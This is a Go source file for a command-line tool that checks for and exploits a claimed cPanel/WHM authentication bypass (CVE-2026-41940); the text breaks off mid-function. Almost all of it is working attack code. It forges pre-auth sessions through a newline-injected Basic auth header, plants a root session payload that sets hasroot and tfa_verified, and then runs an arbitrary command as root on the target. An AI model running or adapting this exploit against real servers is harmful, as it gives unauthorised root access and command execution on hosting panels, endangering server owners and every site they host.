// cp41940 is a single-target probe and one-command executor for CVE-2026-41940
// (cPanel/WHM authentication bypass).
//
// By default it runs check mode: it injects expired=1 into a pre-auth session
// and looks for the expired_session marker. With exploit / -cmd it obtains a
// root WHM session through the same primitive and runs one command.
package main

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"regexp"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

const (
	userAgent    = "cp41940-check/1.0"
	maxBodyBytes = 2 << 20
)

const asciiBanner = ` ██████╗██████╗       ██╗  ██╗ ██╗ █████╗ ██╗  ██╗ ██████╗
██╔════╝██╔══██╗      ██║  ██║███║██╔══██╗██║  ██║██╔═████╗
██║     ██████╔╝█████╗███████║╚██║╚██████║███████║██║██╔██║
██║     ██╔═══╝ ╚════╝╚════██║ ██║ ╚═══██║╚════██║████╔╝██║
╚██████╗██║                ██║ ██║ █████╔╝     ██║╚██████╔╝
 ╚═════╝╚═╝                ╚═╝ ╚═╝ ╚════╝      ╚═╝ ╚═════╝
`

func printBanner() {
	fmt.Println()
	fmt.Print(asciiBanner)
	fmt.Println()
}

// ---------------------------------------------------------------------------
// CLI

// singleTarget accepts exactly one target value; a second -t/-target is an error.
type singleTarget struct {
	value string
	set   bool
}

func (s *singleTarget) String() string { return s.value }

func (s *singleTarget) Set(v string) error {
	if s.set {
		return fmt.Errorf("only one target is allowed")
	}
	s.value = v
	s.set = true
	return nil
}

func normalizeHostOverride(h string) string {
	h = strings.TrimSpace(h)
	if h == "" {
		return ""
	}
	if host, _, err := net.SplitHostPort(h); err == nil {
		h = host
	}
	return cleanHost(h)
}

func parseUsers(raw string) []string {
	out := make([]string, 0, 16)
	for _, u := range strings.Split(raw, ",") {
		u = strings.TrimSpace(u)
		if u != "" {
			out = append(out, u)
		}
	}
	if len(out) == 0 {
		out = append(out, defaultCheckUsers...)
	}
	return out
}

func usage(w *os.File) {
	fmt.Fprintf(w, `cp41940 - CVE-2026-41940 cPanel/WHM authentication bypass

FOR AUTHORIZED TESTING ONLY!

Usage:
  cp41940 check   [options] -t TARGET
  cp41940 exploit [options] -t TARGET [-cmd CMD]
  cp41940 [options] -t TARGET

Target (exactly one):
  -t, -target VALUE      IP:PORT, IP, host:port, URL or [IPv6]:port
  -p, -port N            default port when omitted (default 2087; 443 for whm./cpanel./webmail./webdisk. hosts)
  -s, -scheme MODE       auto | http | https (default auto)
      -timeout SEC       per-request timeout (default 15)
      -retries N         attempts on network error, 1..10 (default 2)
      -hostname HOST     override canonical Host header
      -users a,b,c       cPanel usernames for the cPanel check surface
      -no-alt-ports      probe only the target port (skip WHM 2087/2086 and proxy paths on 443)
      -no-color          disable ANSI colors
  -o, -output FILE       write the result to FILE as readable text

Options:
      -cmd CMD           exploit: run one command after root access is confirmed

Target formats:
  192.0.2.10:2087
  192.0.2.10
  host.example.com:2087
  https://whm.example.com:2087
  [2001:db8::1]:2087

Examples:
  cp41940 check -t 192.0.2.10:2087
  cp41940 check -t https://whm.example.com -o result.txt
  cp41940 exploit -t 192.0.2.10:2087
  cp41940 exploit -t 192.0.2.10:2087 -cmd "id"
`)
}

func main() {
	os.Exit(run(os.Args[1:]))
}

func run(argv []string) int {
	printBanner()
	mode := ""
	if len(argv) > 0 && (argv[0] == "check" || argv[0] == "exploit") {
		mode = argv[0]
		argv = argv[1:]
	}

	fs := flag.NewFlagSet("cp41940", flag.ContinueOnError)
	fs.SetOutput(os.Stderr)
	fs.Usage = func() { usage(os.Stderr) }

	var (
		targetFlag singleTarget
		port       int
		scheme     string
		timeoutSec int
		retries    int
		hostname   string
		usersRaw   string
		noColor    bool
		noAltPorts bool
		output     string
		cmd        string
	)

	fs.Var(&targetFlag, "t", "")
	fs.Var(&targetFlag, "target", "")
	fs.IntVar(&port, "p", 2087, "")
	fs.IntVar(&port, "port", 2087, "")
	fs.StringVar(&scheme, "s", "auto", "")
	fs.StringVar(&scheme, "scheme", "auto", "")
	fs.IntVar(&timeoutSec, "timeout", 15, "")
	fs.IntVar(&retries, "retries", 2, "")
	fs.StringVar(&hostname, "hostname", "", "")
	fs.StringVar(&usersRaw, "users", strings.Join(defaultCheckUsers, ","), "")
	fs.BoolVar(&noColor, "no-color", false, "")
	fs.BoolVar(&noAltPorts, "no-alt-ports", false, "")
	fs.StringVar(&output, "o", "", "")
	fs.StringVar(&output, "output", "", "")
	fs.StringVar(&cmd, "cmd", "", "")

	if err := fs.Parse(argv); err != nil {
		if errors.Is(err, flag.ErrHelp) {
			return 0
		}
		return 2
	}
	if fs.NArg() > 0 {
		fmt.Fprintf(os.Stderr, "error: unexpected argument %q (pass the target with -t)\n", fs.Arg(0))
		return 2
	}

	if cmd != "" {
		mode = "exploit"
	}
	if mode == "" {
		mode = "check"
	}

	scheme = strings.ToLower(strings.TrimSpace(scheme))
	if scheme == "auto" {
		scheme = ""
	}
	if scheme != "" && scheme != "http" && scheme != "https" {
		fmt.Fprintf(os.Stderr, "error: invalid scheme %q (want auto, http or https)\n", scheme)
		return 2
	}
	if port < 1 || port > 65535 {
		fmt.Fprintln(os.Stderr, "error: port must be 1..65535")
		return 2
	}
	if timeoutSec < 1 || timeoutSec > 3600 {
		fmt.Fprintln(os.Stderr, "error: timeout must be 1..3600 seconds")
		return 2
	}
	if retries < 1 || retries > 10 {
		fmt.Fprintln(os.Stderr, "error: retries must be 1..10")
		return 2
	}
	if !targetFlag.set || strings.TrimSpace(targetFlag.value) == "" {
		fmt.Fprintln(os.Stderr, "error: target required (-t), exactly one target")
		return 2
	}

	hostname = normalizeHostOverride(hostname)
	users := parseUsers(usersRaw)

	opt := Options{
		Mode:       mode,
		Timeout:    time.Duration(timeoutSec) * time.Second,
		Retries:    retries,
		Hostname:   hostname,
		Scheme:     scheme,
		Users:      users,
		Cmd:        cmd,
		Output:     output,
		NoAltPorts: noAltPorts,
	}

	target, err := parseTarget(targetFlag.value, targetOptions{
		DefaultPort: port,
		Scheme:      scheme,
	})
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		return 2
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	pal := newPalette(!colorEnabled(noColor))

	fmt.Printf("%s[*]%s %s mode  target=%s  timeout=%ds  retries=%d\n",
		pal.cyan, pal.reset, mode, target.Addr(), timeoutSec, retries)

	runner := NewRunner(ctx, opt)
	res := runner.processTarget(target)
	if err := report(opt, pal, res); err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		return 2
	}
	return 0
}

// ---------------------------------------------------------------------------
// Target parsing (exactly one host per invocation)

type Target struct {
	Host   string
	Port   int
	Scheme string
}

func (t Target) Addr() string {
	return net.JoinHostPort(t.Host, strconv.Itoa(t.Port))
}

func (t Target) BaseURL() string {
	return t.Scheme + "://" + t.Addr()
}

type targetOptions struct {
	DefaultPort int
	Scheme      string
}

func cleanHost(h string) string {
	h = strings.TrimSpace(h)
	h = strings.TrimPrefix(h, "[")
	h = strings.TrimSuffix(h, "]")
	return h
}

func schemeForPort(port int) string {
	switch port {
	case 80, 2080, 2082, 2086, 2095:
		return "http"
	default:
		return "https"
	}
}

func isProxySubdomainHost(host string) bool {
	h := strings.ToLower(host)
	for _, p := range []string{"whm.", "cpanel.", "webmail.", "webdisk."} {
		if strings.HasPrefix(h, p) {
			return true
		}
	}
	return false
}

func resolvePort(host string, explicit, def int) int {
	if explicit > 0 {
		return explicit
	}
	if isProxySubdomainHost(host) {
		return 443
	}
	return def
}

func parsePortStr(s string) (int, error) {
	p, err := strconv.Atoi(strings.TrimSpace(s))
	if err != nil || p < 1 || p > 65535 {
		return 0, fmt.Errorf("invalid port %q", s)
	}
	return p, nil
}

// isPrefixTail reports whether a "/..." suffix looks like a CIDR prefix length
// (0-128) or an IPv4 netmask rather than a URL path.
func isPrefixTail(tail string) bool {
	s := tail
	if i := strings.IndexByte(s, ':'); i >= 0 {
		s = s[:i]
	}
	if n, err := strconv.Atoi(s); err == nil && n >= 0 && n <= 128 {
		return true
	}
	ip := net.ParseIP(s)
	return ip != nil && ip.To4() != nil
}

// rejectRange rejects CIDR, wildcard and range expressions so that one
// invocation can never fan out over several addresses.
func rejectRange(rest string) error {
	if strings.Contains(rest, "*") {
		return fmt.Errorf("wildcards and ranges are not supported: %q (pass exactly one host)", rest)
	}
	hostPart := rest
	if i := strings.IndexByte(hostPart, '/'); i >= 0 {
		hostPart = hostPart[:i]
	}
	if i := strings.IndexByte(hostPart, '-'); i > 0 {
		if ip := net.ParseIP(strings.Trim(hostPart[:i], "[]")); ip != nil && ip.To4() != nil {
			return fmt.Errorf("IP ranges are not supported: %q (pass exactly one host)", rest)
		}
	}
	if i := strings.IndexByte(rest, '/'); i > 0 {
		if ip := net.ParseIP(strings.Trim(rest[:i], "[]")); ip != nil && isPrefixTail(rest[i+1:]) {
			return fmt.Errorf("CIDR ranges are not supported: %q (pass exactly one host)", rest)
		}
	}
	return nil
}

// parseTarget parses exactly one target token. Accepted forms:
//
//	192.0.2.10:2087            host:port
//	192.0.2.10                 host (default port)
//	host.example.com:2087      hostname:port
//	https://whm.example.com    URL (scheme, host, optional port)
//	[2001:db8::1]:2087         IPv6 literal
func parseTarget(token string, opt targetOptions) (Target, error) {
	token = strings.TrimSpace(token)
	if token == "" {
		return Target{}, fmt.Errorf("empty target")
	}
	// One target per invocation: separators and whitespace mean the caller
	// tried to pass more than one value.
	if strings.ContainsAny(token, " \t\r\n,;") {
		return Target{}, fmt.Errorf("exactly one target is allowed, got %q", token)
	}

	scheme := ""
	explicitScheme := false
	rest := token
	if i := strings.Index(rest, "://"); i > 0 {
		scheme = strings.ToLower(rest[:i])
		if scheme != "http" && scheme != "https" {
			return Target{}, fmt.Errorf("unsupported scheme %q", scheme)
		}
		explicitScheme = true
		rest = rest[i+3:]
	}
	if err := rejectRange(rest); err != nil {
		return Target{}, err
	}
	if i := strings.IndexAny(rest, "/?#"); i >= 0 {
		rest = rest[:i]
	}
	if rest == "" {
		return Target{}, fmt.Errorf("bad target %q: no host", token)
	}

	host, port, havePort, err := parseHostPort(rest, token)
	if err != nil {
		return Target{}, err
	}
	if !havePort {
		port = resolvePort(host, 0, opt.DefaultPort)
	}
	sc := ""
	if explicitScheme {
		sc = scheme
	}
	if opt.Scheme != "" {
		sc = opt.Scheme
	}
	if sc == "" {
		sc = schemeForPort(port)
	}
	return Target{Host: host, Port: port, Scheme: sc}, nil
}

// parseHostPort splits host[:port] or [v6][:port] and validates the host.
func parseHostPort(hostPart, token string) (string, int, bool, error) {
	if strings.HasPrefix(hostPart, "[") {
		end := strings.Index(hostPart, "]")
		if end < 0 {
			return "", 0, false, fmt.Errorf("bad IPv6 literal %q", token)
		}
		host := hostPart[1:end]
		if tail := hostPart[end+1:]; strings.HasPrefix(tail, ":") {
			p, err := parsePortStr(tail[1:])
			if err != nil {
				return "", 0, false, err
			}
			return host, p, true, nil
		}
		if tail := hostPart[end+1:]; tail != "" {
			return "", 0, false, fmt.Errorf("bad IPv6 literal %q", token)
		}
		return host, 0, false, nil
	}

	port := 0
	havePort := false
	if idx := strings.LastIndex(hostPart, ":"); idx > 0 && !strings.Contains(hostPart[:idx], ":") {
		p, err := parsePortStr(hostPart[idx+1:])
		if err != nil {
			return "", 0, false, err
		}
		hostPart = hostPart[:idx]
		port, havePort = p, true
	}
	host := cleanHost(hostPart)
	if host == "" {
		return "", 0, false, fmt.Errorf("empty host in %q", token)
	}
	if net.ParseIP(host) == nil {
		for i := 0; i < len(host); i++ {
			c := host[i]
			ok := (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '.' || c == '-' || c == '_'
			if !ok {
				return "", 0, false, fmt.Errorf("bad host %q in %q", host, token)
			}
		}
	}
	return host, port, havePort, nil
}

// ---------------------------------------------------------------------------
// HTTP client

type Options struct {
	Mode       string
	Timeout    time.Duration
	Retries    int
	Hostname   string
	Scheme     string
	Users      []string
	Cmd        string
	Output     string
	NoAltPorts bool
}

type Result struct {
	Target        string
	Status        string
	Canonical     string
	Surface       string
	Version       string
	Token         string
	Session       string
	Command       string
	CommandOutput string
	Detail        string
	Error         string
	ElapsedMs     int64
}

var (
	reCpsess10     = regexp.MustCompile(`/cpsess\d{10}`)
	reCpsessAny    = regexp.MustCompile(`/(cpsess\d+)`)
	reLocationHost = regexp.MustCompile(`^https?://(\[[^\]]+\]|[^/:?#]+)`)
	reVersion      = regexp.MustCompile(`"version"\s*:\s*"([^"]+)"`)
)

type httpResp struct {
	Status int
	Header http.Header
	Body   []byte
}

type Runner struct {
	ctx      context.Context
	opt      Options
	noFollow *http.Client
	follow   *http.Client
}

var legacyCipherSuites = []uint16{
	tls.TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA,
	tls.TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA,
	tls.TLS_RSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_RSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_RSA_WITH_AES_128_CBC_SHA,
	tls.TLS_RSA_WITH_AES_256_CBC_SHA,
}

func NewRunner(ctx context.Context, opt Options) *Runner {
	tr := &http.Transport{
		Proxy: http.ProxyFromEnvironment,
		DialContext: (&net.Dialer{
			Timeout:   opt.Timeout,
			KeepAlive: 30 * time.Second,
		}).DialContext,
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true,
			MinVersion:         tls.VersionTLS10,
			CipherSuites:       legacyCipherSuites,
		},
		TLSHandshakeTimeout:   opt.Timeout,
		ResponseHeaderTimeout: opt.Timeout,
		MaxIdleConns:          200,
		MaxIdleConnsPerHost:   4,
		IdleConnTimeout:       30 * time.Second,
		ForceAttemptHTTP2:     false,
	}
	noFollow := &http.Client{
		Timeout:   opt.Timeout,
		Transport: tr,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	follow := &http.Client{
		Timeout:   opt.Timeout,
		Transport: tr,
	}
	return &Runner{ctx: ctx, opt: opt, noFollow: noFollow, follow: follow}
}

func hostHeader(canonical string, t Target) string {
	if (t.Scheme == "https" && t.Port == 443) || (t.Scheme == "http" && t.Port == 80) {
		return canonical
	}
	return net.JoinHostPort(canonical, strconv.Itoa(t.Port))
}

func (r *Runner) request(t Target, canonical, method, path string, headers map[string]string, form url.Values, follow bool) (*httpResp, error) {
	if !strings.HasPrefix(path, "/") {
		path = "/" + path
	}
	targetURL := t.BaseURL() + path
	client := r.noFollow
	if follow {
		client = r.follow
	}
	attempts := r.opt.Retries
	if attempts < 1 {
		attempts = 1
	}
	var lastErr error
	for attempt := 0; attempt < attempts; attempt++ {
		if err := r.ctx.Err(); err != nil {
			return nil, err
		}
		var body io.Reader
		if form != nil {
			body = strings.NewReader(form.Encode())
		}
		req, err := http.NewRequestWithContext(r.ctx, method, targetURL, body)
		if err != nil {
			return nil, err
		}
		req.Header.Set("User-Agent", userAgent)
		req.Header.Set("Accept", "*/*")
		if form != nil && (method == http.MethodPost || method == http.MethodPut) {
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
		for k, v := range headers {
			if strings.EqualFold(k, "Host") {
				req.Host = v
			} else {
				req.Header.Set(k, v)
			}
		}
		if canonical != "" {
			req.Host = hostHeader(canonical, t)
		}
		resp, err := client.Do(req)
		if err != nil {
			lastErr = err
			if attempt+1 < attempts {
				select {
				case <-r.ctx.Done():
					return nil, r.ctx.Err()
				case <-time.After(time.Duration(attempt+1) * 250 * time.Millisecond):
				}
			}
			continue
		}
		data, readErr := io.ReadAll(io.LimitReader(resp.Body, maxBodyBytes))
		resp.Body.Close()
		if readErr != nil {
			lastErr = readErr
			continue
		}
		return &httpResp{Status: resp.StatusCode, Header: resp.Header, Body: data}, nil
	}
	if lastErr == nil {
		lastErr = fmt.Errorf("request failed")
	}
	return nil, lastErr
}

func (r *Runner) discoverCanonical(t Target) (string, error) {
	if r.opt.Hostname != "" {
		return r.opt.Hostname, nil
	}
	resp, err := r.request(t, t.Host, http.MethodGet, "/openid_connect/cpanelid", nil, nil, false)
	if err != nil {
		return "", err
	}
	m := reLocationHost.FindStringSubmatch(strings.TrimSpace(resp.Header.Get("Location")))
	if len(m) == 2 {
		if h := cleanHost(m[1]); h != "" {
			return h, nil
		}
	}
	return t.Host, nil
}

func (r *Runner) processTarget(t Target) Result {
	start := time.Now()
	canonical, err := r.discoverCanonical(t)
	if err != nil {
		return Result{
			Target:    t.Addr(),
			Status:    "ERROR",
			Error:     snippet(err.Error(), 300),
			ElapsedMs: time.Since(start).Milliseconds(),
		}
	}
	var res Result
	if r.opt.Mode == "check" {
		res = r.checkTarget(t, canonical)
	} else {
		res = r.exploitTarget(t, canonical)
	}
	res.ElapsedMs = time.Since(start).Milliseconds()
	return res
}

func (r *Runner) portsReachable(host string, ports map[int]bool) map[int]bool {
	reach := make(map[int]bool, len(ports))
	if len(ports) == 0 {
		return reach
	}
	dialTimeout := 2 * time.Second
	if r.opt.Timeout < dialTimeout {
		dialTimeout = r.opt.Timeout
	}
	var mu sync.Mutex
	var wg sync.WaitGroup
	for port := range ports {
		wg.Add(1)
		go func(port int) {
			defer wg.Done()
			d := net.Dialer{Timeout: dialTimeout}
			conn, err := d.DialContext(r.ctx, "tcp", net.JoinHostPort(host, strconv.Itoa(port)))
			mu.Lock()
			reach[port] = err == nil
			mu.Unlock()
			if conn != nil {
				conn.Close()
			}
		}(port)
	}
	wg.Wait()
	return reach
}

func pctEncode(s string, keepSlash bool) string {
	const hexDigits = "0123456789ABCDEF"
	var b strings.Builder
	b.Grow(len(s) + 8)
	for i := 0; i < len(s); i++ {
		c := s[i]
		if (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
			c == '-' || c == '_' || c == '.' || c == '~' || (keepSlash && c == '/') {
			b.WriteByte(c)
			continue
		}
		b.WriteByte('%')
		b.WriteByte(hexDigits[c>>4])
		b.WriteByte(hexDigits[c&15])
	}
	return b.String()
}

func cookieFromHeader(h http.Header, name string) string {
	for _, line := range h.Values("Set-Cookie") {
		first := line
		if i := strings.IndexByte(first, ';'); i >= 0 {
			first = first[:i]
		}
		first = strings.TrimSpace(first)
		k, v, ok := strings.Cut(first, "=")
		if ok && strings.EqualFold(strings.TrimSpace(k), name) {
			return strings.TrimSpace(v)
		}
	}
	return ""
}

func decodeCookieValue(raw string) string {
	if v, err := url.PathUnescape(raw); err == nil {
		return v
	}
	return raw
}

func sessionBaseFromCookie(raw string) string {
	dec := decodeCookieValue(raw)
	if i := strings.IndexByte(dec, ','); i >= 0 {
		dec = dec[:i]
	}
	return dec
}

func randomHex(n int) string {
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())[:2*n]
	}
	return hex.EncodeToString(buf)
}

func randomUser() string {
	return "u" + randomHex(5)
}

// ---------------------------------------------------------------------------
// Check mode

var defaultCheckUsers = []string{
	"root", "admin", "cpanel", "webmaster", "test",
	"guest", "info", "user", "example",
}

type checkJob struct {
	t      Target
	prefix string
	cookie string
	label  string
	users  []string
}

func (r *Runner) buildCheckJobs(t Target) []checkJob {
	randUsers := []string{randomUser()}
	cpUsers := r.opt.Users
	var jobs []checkJob
	seen := make(map[string]bool)

	add := func(port int, scheme, prefix, cookie, label string, users []string) {
		key := fmt.Sprintf("%d|%s", port, prefix)
		if seen[key] {
			return
		}
		seen[key] = true
		jobs = append(jobs, checkJob{
			t:      Target{Host: t.Host, Port: port, Scheme: scheme},
			prefix: prefix,
			cookie: cookie,
			label:  label,
			users:  users,
		})
	}

	whmPort := t.Port == 2087 || t.Port == 2086
	cpPort := t.Port == 2083 || t.Port == 2082

	if r.opt.NoAltPorts {
		switch {
		case whmPort:
			add(t.Port, t.Scheme, "", "whostmgrsession", fmt.Sprintf("whm@%d", t.Port), randUsers)
		case cpPort:
			add(t.Port, t.Scheme, "", "cpsession", fmt.Sprintf("cpanel@%d", t.Port), cpUsers)
		default:
			add(t.Port, t.Scheme, "/___proxy_subdomain_whm", "whostmgrsession", fmt.Sprintf("whm-proxy@%d", t.Port), randUsers)
			add(t.Port, t.Scheme, "/___proxy_subdomain_cpanel", "cpsession", fmt.Sprintf("cpanel-proxy@%d", t.Port), cpUsers)
		}
		return jobs
	}

	if t.Port != 2087 {
		add(2087, "https", "", "whostmgrsession", "whm@2087", randUsers)
	}
	if t.Port != 2086 {
		add(2086, "http", "", "whostmgrsession", "whm@2086", randUsers)
	}
	if !whmPort && !cpPort {
		add(t.Port, t.Scheme, "/___proxy_subdomain_whm", "whostmgrsession", fmt.Sprintf("whm-proxy@%d", t.Port), randUsers)
	}
	add(443, "https", "/___proxy_subdomain_whm", "whostmgrsession", "whm-proxy@443", randUsers)
	if whmPort {
		add(t.Port, t.Scheme, "", "whostmgrsession", fmt.Sprintf("whm@%d", t.Port), randUsers)
	}

	add(443, "https", "/___proxy_subdomain_cpanel", "cpsession", "cpanel-proxy@443", cpUsers)
	if cpPort {
		add(t.Port, t.Scheme, "", "cpsession", fmt.Sprintf("cpanel@%d", t.Port), cpUsers)
	}
	if !whmPort && !cpPort {
		add(t.Port, t.Scheme, "/___proxy_subdomain_cpanel", "cpsession", fmt.Sprintf("cpanel-proxy@%d", t.Port), cpUsers)
	}
	return jobs
}

func (r *Runner) filterReachableAlt(t Target, jobs []checkJob) []checkJob {
	ports := make(map[int]bool)
	for _, j := range jobs {
		if j.t.Port != t.Port {
			ports[j.t.Port] = true
		}
	}
	if len(ports) == 0 {
		return jobs
	}
	reach := r.portsReachable(t.Host, ports)

	out := make([]checkJob, 0, len(jobs))
	for _, j := range jobs {
		if j.t.Port == t.Port || reach[j.t.Port] {
			out = append(out, j)
		}
	}
	return out
}

func (r *Runner) checkTarget(t Target, canonical string) Result {
	res := Result{Target: t.Addr(), Canonical: canonical}
	jobs := r.filterReachableAlt(t, r.buildCheckJobs(t))

	connected := false
	var lastErr error
	for _, job := range jobs {
		if r.ctx.Err() != nil {
			break
		}
		vuln, got, err := r.probeSurfaceUsers(job, canonical)
		if got {
			connected = true
		}
		if err != nil {
			lastErr = err
		}
		if vuln {
			res.Status = "VULNERABLE"
			res.Surface = job.label
			return res
		}
		if r.ctx.Err() != nil {
			break
		}
	}

	if r.ctx.Err() != nil {
		res.Status = "ERROR"
		res.Error = "interrupted"
		return res
	}
	if !connected {
		res.Status = "ERROR"
		if lastErr != nil {
			res.Error = snippet(lastErr.Error(), 300)
		} else {
			res.Error = "no response"
		}
		return res
	}
	res.Status = "NOT_VULNERABLE"
	return res
}

type probeOutcome struct {
	vuln bool
	got  bool
	err  error
}

func (r *Runner) probeSurfaceUsers(job checkJob, canonical string) (bool, bool, error) {
	if len(job.users) <= 1 {
		user := ""
		if len(job.users) == 1 {
			user = job.users[0]
		} else {
			user = randomUser()
		}
		return r.probeSurface(job.t, canonical, job.prefix, job.cookie, user)
	}

	ctx, cancel := context.WithCancel(r.ctx)
	defer cancel()
	out := make(chan probeOutcome, len(job.users))
	sem := make(chan struct{}, 6)
	var wg sync.WaitGroup
	for _, u := range job.users {
		wg.Add(1)
		go func(user string) {
			defer wg.Done()
			select {
			case sem <- struct{}{}:
			case <-ctx.Done():
				return
			}
			defer func() { <-sem }()
			if ctx.Err() != nil {
				return
			}
			v, got, err := r.probeSurface(job.t, canonical, job.prefix, job.cookie, user)
			if v {
				cancel()
			}
			out <- probeOutcome{vuln: v, got: got, err: err}
		}(u)
	}
	go func() {
		wg.Wait()
		close(out)
	}()

	connected := false
	vuln := false
	var lastErr error
	for o := range out {
		if o.got {
			connected = true
		}
		if o.err != nil {
			lastErr = o.err
		}
		if o.vuln {
			vuln = true
			cancel()
		}
	}
	if vuln {
		return true, connected, nil
	}
	return false, connected, lastErr
}

func (r *Runner) probeSurface(t Target, canonical, prefix, cookieName, user string) (vuln bool, gotHTTP bool, err error) {
	resp, err := r.request(t, canonical, http.MethodGet, prefix+"/login", nil, nil, false)
	if err != nil {
		return false, false, err
	}
	raw := cookieFromHeader(resp.Header, cookieName)
	if raw == "" {
		return false, true, nil
	}
	decoded := decodeCookieValue(raw)
	comma := strings.IndexByte(decoded, ',')
	if comma < 0 {
		return false, true, nil
	}
	sessionName := decoded[:comma]
	auth := base64.StdEncoding.EncodeToString([]byte(user + ":\xff\nexpired=1"))
	resp, err = r.request(t, canonical, http.MethodGet, prefix+"/", map[string]string{
		"Authorization": "Basic " + auth,
		"Cookie":        cookieName + "=" + pctEncode(sessionName, false),
	}, nil, false)
	if err != nil {
		return false, true, err
	}
	token := reCpsessAny.FindString(resp.Header.Get("Location"))
	if token == "" {
		return false, true, nil
	}
	resp, err = r.request(t, canonical, http.MethodGet, prefix+token+"/", map[string]string{
		"Cookie": cookieName + "=" + raw,
	}, nil, false)
	if err != nil {
		return false, true, err
	}
	if bytes.Contains(resp.Body, []byte("msg_code:[expired_session]")) {
		return true, true, nil
	}
	return false, true, nil
}

// ---------------------------------------------------------------------------
// Exploit mode

const rootPayload = "root:x\r\nsuccessful_internal_auth_with_timestamp=9999999999\r\nuser=root\r\ntfa_verified=1\r\nhasroot=1"

var propagatePaths = []string{
	"/scripts2/listaccts",
	"/scripts2/showaccts",
	"/scripts2/suspendacct",
	"/scripts2/killacct",
	"/scripts/listaccts",
	"/whm/index.cgi",
	"/json-api/cpanel",
}

type targetSession struct {
	r           *Runner
	t           Target
	canonical   string
	prefix      string
	label       string
	cookieName  string
	sessionBase string
	token       string
	version     string
}

type explSurface struct {
	t      Target
	prefix string
	label  string
}

func (r *Runner) buildExploitSurfaces(t Target) []explSurface {
	var out []explSurface
	seen := make(map[string]bool)
	add := func(port int, scheme, prefix, label string) {
		key := fmt.Sprintf("%d|%s", port, prefix)
		if seen[key] {
			return
		}
		seen[key] = true
		out = append(out, explSurface{
			t:      Target{Host: t.Host, Port: port, Scheme: scheme},
			prefix: prefix,
			label:  label,
		})
	}

	whmPort := t.Port == 2087 || t.Port == 2086
	cpPort := t.Port == 2083 || t.Port == 2082

	if r.opt.NoAltPorts {
		switch {
		case whmPort:
			add(t.Port, t.Scheme, "", fmt.Sprintf("whm@%d", t.Port))
		default:
			add(t.Port, t.Scheme, "", fmt.Sprintf("direct@%d", t.Port))
			add(t.Port, t.Scheme, "/___proxy_subdomain_whm", fmt.Sprintf("whm-proxy@%d", t.Port))
		}
		return out
	}

	if t.Port != 2087 {
		add(2087, "https", "", "whm@2087")
	}
	if t.Port == 443 {
		add(443, "https", "", "direct@443")
	} else if !whmPort && !cpPort {
		add(t.Port, t.Scheme, "", fmt.Sprintf("direct@%d", t.Port))
		add(t.Port, t.Scheme, "/___proxy_subdomain_whm", fmt.Sprintf("whm-proxy@%d", t.Port))
	}
	add(443, "https", "/___proxy_subdomain_whm", "whm-proxy@443")
	if t.Port != 2086 {
		add(2086, "http", "", "whm@2086")
	}
	if whmPort {
		add(t.Port, t.Scheme, "", fmt.Sprintf("whm@%d", t.Port))
	}
	if cpPort {
		add(t.Port, t.Scheme, "", fmt.Sprintf("direct@%d", t.Port))
	}
	return out
}

func (r *Runner) filterReachableExploit(t Target, surfaces []explSurface) []explSurface {
	ports := make(map[int]bool)
	for _, s := range surfaces {
		if s.t.Port != t.Port {
			ports[s.t.Port] = true
		}
	}
	if len(ports) == 0 {
		return surfaces
	}
	reach := r.portsReachable(t.Host, ports)
	out := make([]explSurface, 0, len(surfaces))
	for _, s := range surfaces {
		if s.t.Port == t.Port || reach[s.t.Port] {
			out = append(out, s)
		}
	}
	return out
}

func (r *Runner) exploitTarget(t Target, canonical string) Result {
	res := Result{Target: t.Addr(), Canonical: canonical, Command: r.opt.Cmd}

	surfaces := r.filterReachableExploit(t, r.buildExploitSurfaces(t))

	gotHTTP := false
	sawToken := false
	var lastErr error
	var lastPartial *targetSession

	for _, surf := range surfaces {
		if r.ctx.Err() != nil {
			break
		}
		ts := &targetSession{r: r, t: surf.t, canonical: canonical, prefix: surf.prefix, label: surf.label}

		name, base, got, err := ts.mintSession()
		if got {
			gotHTTP = true
		}
		if err != nil {
			lastErr = err
		}
		if name == "" || base == "" {
			continue
		}
		ts.cookieName = name
		ts.sessionBase = base

		token, err := ts.injectSession()
		if err != nil {
			lastErr = err
		}
		if token == "" {
			continue
		}
		sawToken = true
		ts.token = token

		ts.propagate()

		ok, version := ts.verifyRoot()
		if ok {
			if version == "" {
				version = ts.fetchVersion()
			}
			ts.version = version
			res.Status = "EXPLOITED"
			res.Surface = surf.label
			res.Version = version
			res.Token = token
			res.Session = base
			if r.opt.Cmd != "" {
				out, err := ts.execute(r.opt.Cmd)
				if err != nil {
					res.Status = "PARTIAL"
					res.Error = "cmd: " + snippet(err.Error(), 200)
				} else {
					res.CommandOutput = out
				}
			}
			return res
		}

		probeUser := randomUser()
		if ts.cookieName == "cpsession" && len(r.opt.Users) > 0 {
			probeUser = r.opt.Users[0]
		}
		if confirmed, _, _ := r.probeSurface(ts.t, canonical, ts.prefix, ts.cookieName, probeUser); confirmed {
			cp := *ts
			lastPartial = &cp
		}
	}

	if r.ctx.Err() != nil && !gotHTTP {
		res.Status = "ERROR"
		res.Error = "interrupted"
		return res
	}
	if !gotHTTP {
		res.Status = "ERROR"
		if lastErr != nil {
